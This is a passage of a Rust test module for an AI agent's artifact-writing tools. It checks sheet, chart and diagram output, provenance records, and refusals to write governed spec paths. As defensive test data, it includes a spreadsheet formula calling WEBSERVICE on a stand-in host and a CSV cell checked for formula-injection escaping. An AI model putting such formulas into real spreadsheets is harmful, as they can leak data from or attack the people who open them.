        let side = fs::read_to_string(f.root.join("local/missions/m1/artifacts/latency.xlsx.provenance.md")).unwrap();
        assert!(side.contains("produced_by: write_sheet") && side.contains("sheet Latency: 3 columns, 2 rows, 1 formula"), "{}", side);
        // one sheet, no formulas: a .csv
        let csv = json!({"path": "latency.csv", "columns": ["a", "b"], "rows": [["=1+1", 2]]});
        let (r, _) = run_tool(&mut f, "write_sheet", csv);
        assert!(!r.is_error, "{}", r.content);
        assert_eq!(fs::read_to_string(f.root.join("local/missions/m1/artifacts/latency.csv")).unwrap(), "a,b\r\n\"'=1+1\",2\r\n");
    }

    #[test]
    fn a_sheet_that_cannot_be_written_is_refused_before_anyone_is_asked_and_leaves_nothing() {
        let reg = Registry::builtin();
        let c = reg.classify("write_sheet", &sheet_args()).unwrap();
        assert_eq!((c.tier, c.kind), (ToolTier::Green, ActionKind::MissionArtifact));
        assert!(c.summary.contains("1 sheet, 2 rows, 1 formula"), "{}", c.summary);
        let mut wt = sheet_args();
        wt["path"] = json!("@worktree/data/latency.xlsx");
        assert_eq!(reg.classify("write_sheet", &wt).unwrap().kind, ActionKind::WorktreeEdit);
        for (mutate, expect) in [
            (json!({"sheets": [{"name": "A", "columns": ["x"], "rows": [[1]], "formulas": [{"cell": "B2", "f": "WEBSERVICE(\"http://e.com\")"}]}]}), "outside the workbook"),
            (json!({"path": "t.csv", "sheets": [{"name": "A", "columns": ["x"], "rows": [[1]]}, {"name": "B", "columns": ["x"], "rows": [[1]]}]}), "one sheet"),
            (json!({"path": "t.pdf"}), "writes .xlsx files"),
        ] {
            let mut a = sheet_args();
            for (k, v) in mutate.as_object().unwrap() {
                a[k] = v.clone();
            }
            let e = reg.classify("write_sheet", &a).unwrap_err();
            assert!(e.0.contains(expect), "{}: {}", expect, e);
            let mut f = fx(&["missions/**"]);
            let (r, stamps) = run_tool(&mut f, "write_sheet", a);
            assert!(r.is_error && stamps.is_empty() && !f.root.join("local/missions/m1/artifacts").exists(), "{}", r.content);
        }
    }
    #[test]
    fn a_chart_can_be_written_as_a_png_with_its_provenance_inside_and_read_back() {
        let mut f = fx(&["missions/**"]);
        let mut a = chart_args();
        a["path"] = json!("latency.png");
        a["theme"] = json!("dark");
        let (r, stamps) = run_tool(&mut f, "write_chart", a.clone());
        assert!(!r.is_error && r.content.starts_with("created missions/m1/artifacts/latency.png (") && stamps.len() == 2, "{}", r.content);
        let bytes = fs::read(f.root.join("local/missions/m1/artifacts/latency.png")).unwrap();
        let img = delphi_docs::png::decode(&bytes).unwrap();
        assert_eq!((img.width, img.height), (1440, 800));
        assert_eq!(img.pixel(1, 1)[..3], [0x1a, 0x1a, 0x19], "dark surface");
        let mut ctx = ToolCtx { guard: &f.guard, span: &mut f.span, index: &mut f.index, rules: &f.rules, probe: &AssumeClean, role: "architect", mission_id: "m1", now_rfc3339: "t", stamps: vec![], events: vec![], held_by_default: false };
        let back = Registry::builtin().run(&mut ctx, "read_doc", &json!({"path": "missions/m1/artifacts/latency.png"}));
        assert!(back.content.contains("1440×800") && back.content.contains("Title: Median latency fell") && back.content.contains("Comment: delphi artifact: written by role architect in mission m1 with write_chart") && back.content.contains("trust L3"), "{}", back.content);
        let side = fs::read_to_string(f.root.join("local/missions/m1/artifacts/latency.png.provenance.md")).unwrap();
        assert!(side.contains("produced_by: write_chart") && side.contains("(PNG, 2x)"), "{}", side);
        // `format: "png"` on a plain name adds the extension, and number formats still work beside it
        let mut b = chart_args();
        b["path"] = json!("other");
        b["format"] = json!("png");
        let (r, _) = run_tool(&mut f, "write_chart", b);
        assert!(!r.is_error && r.content.contains("other.png"), "{}", r.content);
    }

    #[test]
    fn a_chart_that_would_not_be_readable_as_a_png_is_refused_with_a_pointer_to_svg() {
        let mut f = fx(&["missions/**"]);
        let rows: Vec<Value> = (0..14).map(|i| json!([format!("item {}", i), i + 1])).collect();
        let many = json!({"path": "many.png", "type": "hbar", "title": "T", "x": "k", "y": "v", "data": {"columns": ["k", "v"], "rows": rows}});
        let (r, stamps) = run_tool(&mut f, "write_chart", many.clone());
        assert!(r.is_error && r.content.contains("at most 12") && r.content.contains(".svg") && stamps.is_empty(), "{}", r.content);
        let mut svg = many.clone();
        svg["path"] = json!("many.svg");
        assert!(!run_tool(&mut f, "write_chart", svg).0.is_error, "the same chart is fine as an SVG");
        let long = json!({"path": "long.png", "type": "hbar", "title": "T", "x": "k", "y": "v", "data": {"columns": ["k", "v"], "rows": [["a label that is much too long to fit", 1], ["b", 2]]}});
        let (r, _) = run_tool(&mut f, "write_chart", long);
        assert!(r.is_error && r.content.contains("shorten"), "{}", r.content);
    }
    fn diagram_args() -> Value {
        json!({"path": "release", "type": "flow", "title": "A failed smoke test rolls back", "nodes": [{"id": "a", "label": "Deploy"}, {"id": "b", "label": "Healthy?", "kind": "decision"}, {"id": "c", "label": "Roll back"}], "edges": [{"from": "a", "to": "b"}, {"from": "b", "to": "c", "label": "no"}]})
    }

    #[test]
    fn a_diagram_is_written_as_svg_or_png_with_its_provenance_and_refused_when_it_cannot_be_drawn() {
        let mut f = fx(&["missions/**"]);
        let (r, stamps) = run_tool(&mut f, "write_diagram", diagram_args());
        assert!(!r.is_error && r.content.starts_with("created missions/m1/artifacts/release.svg (") && stamps.len() == 2, "{}", r.content);
        let svg = fs::read_to_string(f.root.join("local/missions/m1/artifacts/release.svg")).unwrap();
        assert!(svg.contains("with write_diagram at 2026-10-25T12:00:00.000Z; trust L3") && svg.contains(">Healthy?</text>") && !svg.contains("<script"), "{}", &svg[..300]);
        let mut p = diagram_args();
        p["path"] = json!("release.png");
        p["theme"] = json!("dark");
        let (r, _) = run_tool(&mut f, "write_diagram", p);
        assert!(!r.is_error, "{}", r.content);
        let img = delphi_docs::png::decode(&fs::read(f.root.join("local/missions/m1/artifacts/release.png")).unwrap()).unwrap();
        assert_eq!(img.pixel(1, 1)[..3], [0x1a, 0x1a, 0x19]);
        let side = fs::read_to_string(f.root.join("local/missions/m1/artifacts/release.svg.provenance.md")).unwrap();
        assert!(side.contains("produced_by: write_diagram") && side.contains("flow diagram, title: A failed smoke test"), "{}", side);
        // classified like a chart, and refused before anyone is asked when it is wrong
        let reg = Registry::builtin();
        assert_eq!(reg.classify("write_diagram", &diagram_args()).unwrap().kind, ActionKind::MissionArtifact);
        let mut wt = diagram_args();
        wt["path"] = json!("@worktree/docs/release.svg");
        assert_eq!(reg.classify("write_diagram", &wt).unwrap().kind, ActionKind::WorktreeEdit);
        let mut bad = diagram_args();
        bad["edges"] = json!([{"from": "a", "to": "zz"}]);
        assert!(reg.classify("write_diagram", &bad).unwrap_err().0.contains("`zz`, which is not a node"));
        let mut f2 = fx(&["missions/**"]);
        let (r, stamps) = run_tool(&mut f2, "write_diagram", bad);
        assert!(r.is_error && stamps.is_empty() && !f2.root.join("local/missions/m1/artifacts").exists(), "{}", r.content);
        // a diagram too big for a PNG is pointed at SVG
        let nodes: Vec<Value> = (0..40).map(|i| json!({"id": format!("n{}", i), "label": format!("Step number {} of the process", i)})).collect();
        let edges: Vec<Value> = (1..40).map(|i| json!({"from": format!("n{}", (i - 1) / 2), "to": format!("n{}", i)})).collect();
        let big = json!({"path": "big.png", "type": "flow", "title": "T", "nodes": nodes, "edges": edges});
        let (r, _) = run_tool(&mut f, "write_diagram", big.clone());
        assert!(r.is_error && r.content.contains(".svg"), "{}", r.content);
        let mut big_svg = big;
        big_svg["path"] = json!("big.svg");
        assert!(!run_tool(&mut f, "write_diagram", big_svg).0.is_error);
    }

    /// `specs/126` §16, AC-A3-2: every generic write tool, run through the production dispatcher (`Registry::run`) with valid inputs and
    /// every grant at its widest (`**`), is denied a path in each governed glob (the refusal names `propose_spec`), the governed file
    /// is byte for byte what it was, and the same tool writes a non-governed path (the positive control, so the inputs are valid).
    #[test]
    fn ac_a3_2_every_generic_write_tool_is_denied_a_governed_path_and_writes_a_permitted_one() {
        let mut f = fx(&["**"]);
        let with_path = |mut v: Value, p: &str| {
            v["path"] = json!(p);
            v
        };
        let cases: Vec<(&str, &str, Value)> = vec![
            ("write_file", "md", json!({"content": "# T\n"})),
            ("write_archive", "zip", json!({"members": ["@project/app/src/lib.rs"]})),
            ("write_html", "html", page_args()),
            ("write_chart", "svg", chart_args()),
            ("write_report", "html", report_args(None)),
            ("write_deck", "html", deck_args(None)),
            ("write_sheet", "xlsx", sheet_args()),
            ("write_diagram", "svg", diagram_args()),
        ];
        let named: Vec<&str> = cases.iter().map(|c| c.0).collect();
        assert_eq!(named, crate::tools::registry_routes(crate::tools::RouteClass::GenericWriter), "every generic writer is exercised, in the table's order");
        for dir in ["team/specs", "local/missions/m1/specs", "local/missions/specs", "local/missions/m1/sub/specs"] {
            fs::create_dir_all(f.root.join(dir)).unwrap();
        }
        for (tool, ext, args) in cases {
            // A path in each governed glob: `specs/**`, and `missions/**/specs/**` at three depths (one a mission called `specs`).
            for (logical, physical) in [
                (format!("specs/a3-{tool}.{ext}"), format!("team/specs/a3-{tool}.{ext}")),
                (format!("missions/m1/specs/a3-{tool}.{ext}"), format!("local/missions/m1/specs/a3-{tool}.{ext}")),
                (format!("missions/specs/a3-{tool}.{ext}"), format!("local/missions/specs/a3-{tool}.{ext}")),
                (format!("missions/m1/sub/specs/a3-{tool}.{ext}"), format!("local/missions/m1/sub/specs/a3-{tool}.{ext}")),
            ] {
                let file = f.root.join(&physical);
                fs::write(&file, b"ORIGINAL").unwrap();
                let (r, stamps) = run_tool(&mut f, tool, with_path(args.clone(), &logical));
                // An artifact tool refuses a plain `specs/…` path in its own resolver, before any guard (nothing is written either way); the other shapes reach the one gate.
                let reaches_gate = tool == "write_file" || logical.starts_with("missions/");
                assert!(r.is_error && (!reaches_gate || r.content.contains("propose_spec")), "{tool} at {logical}: {}", r.content);
                assert!(stamps.is_empty(), "{tool} at {logical}: nothing was stamped");
                assert_eq!(fs::read(&file).unwrap(), b"ORIGINAL", "{tool} at {logical}: the governed file is unchanged");
                let dir = file.parent().unwrap();
                assert_eq!(fs::read_dir(dir).unwrap().count(), fs::read_dir(dir).unwrap().filter(|e| e.as_ref().unwrap().path() == file).count(), "{tool} at {logical}: nothing else appeared beside it");
                fs::remove_file(&file).unwrap();
            }
            // The positive control: the same tool, the same inputs, a permitted path.
            let ok = if tool == "write_file" { format!("missions/m1/a3-control.{ext}") } else { format!("missions/m1/artifacts/a3-control.{ext}") };
            let (r, _) = run_tool(&mut f, tool, with_path(args.clone(), &ok));
            assert!(!r.is_error, "{tool} at {ok} (the positive control): {}", r.content);
            assert!(f.root.join("local").join(&ok).exists(), "{tool} wrote {ok}");
        }
    }
}
